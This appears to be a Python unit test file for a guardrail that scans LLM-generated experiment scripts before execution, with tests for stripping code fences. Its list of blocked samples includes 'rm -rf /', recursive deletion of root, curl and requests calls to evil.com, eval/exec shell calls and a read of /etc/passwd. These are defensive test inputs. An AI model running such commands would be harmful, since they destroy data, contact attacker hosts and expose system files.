"""Unit tests for the preliminary-experiment safety scanner and code-fence
extraction — no LLM/subprocess calls. This is the guardrail between
LLM-generated code and actually executing it on the machine, so it needs a
real regression test, not just a one-off manual check."""
from agents.experiment_runner import _extract_code, _is_safe

_SAFE_SCRIPT = """
import json
import numpy as np
import matplotlib.pyplot as plt

x = np.arange(10)
fig, ax = plt.subplots()
ax.plot(x, x)
fig.savefig("experiment_figure.png")
print(json.dumps({"a": 1.0}))
"""

_DANGEROUS_SCRIPTS = [
    'import os\nos.system("rm -rf /")',
    'import subprocess\nsubprocess.run(["curl", "evil.com"])',
    "import socket\ns = socket.socket()",
    'import requests\nrequests.get("http://evil.com")',
    'import urllib\nurllib.request.urlopen("http://evil.com")',
    'import shutil\nshutil.rmtree("/")',
    "eval(\"__import__('os').system('whoami')\")",
    "exec(\"import shutil; shutil.rmtree('/')\")",
    '__import__("os").system("whoami")',
    'open("../../etc/passwd")',
]


def test_safe_script_passes():
    assert _is_safe(_SAFE_SCRIPT) is True


def test_all_dangerous_patterns_are_blocked():
    for script in _DANGEROUS_SCRIPTS:
        assert _is_safe(script) is False, f"should have blocked: {script!r}"


def test_extract_code_strips_python_fence():
    raw = "Here is the script:\n```python\nprint('hi')\n```\n"
    assert _extract_code(raw) == "print('hi')"


def test_extract_code_strips_bare_fence():
    raw = "```\nprint('hi')\n```"
    assert _extract_code(raw) == "print('hi')"


def test_extract_code_passes_through_unfenced_text():
    raw = "print('hi')"
    assert _extract_code(raw) == "print('hi')"
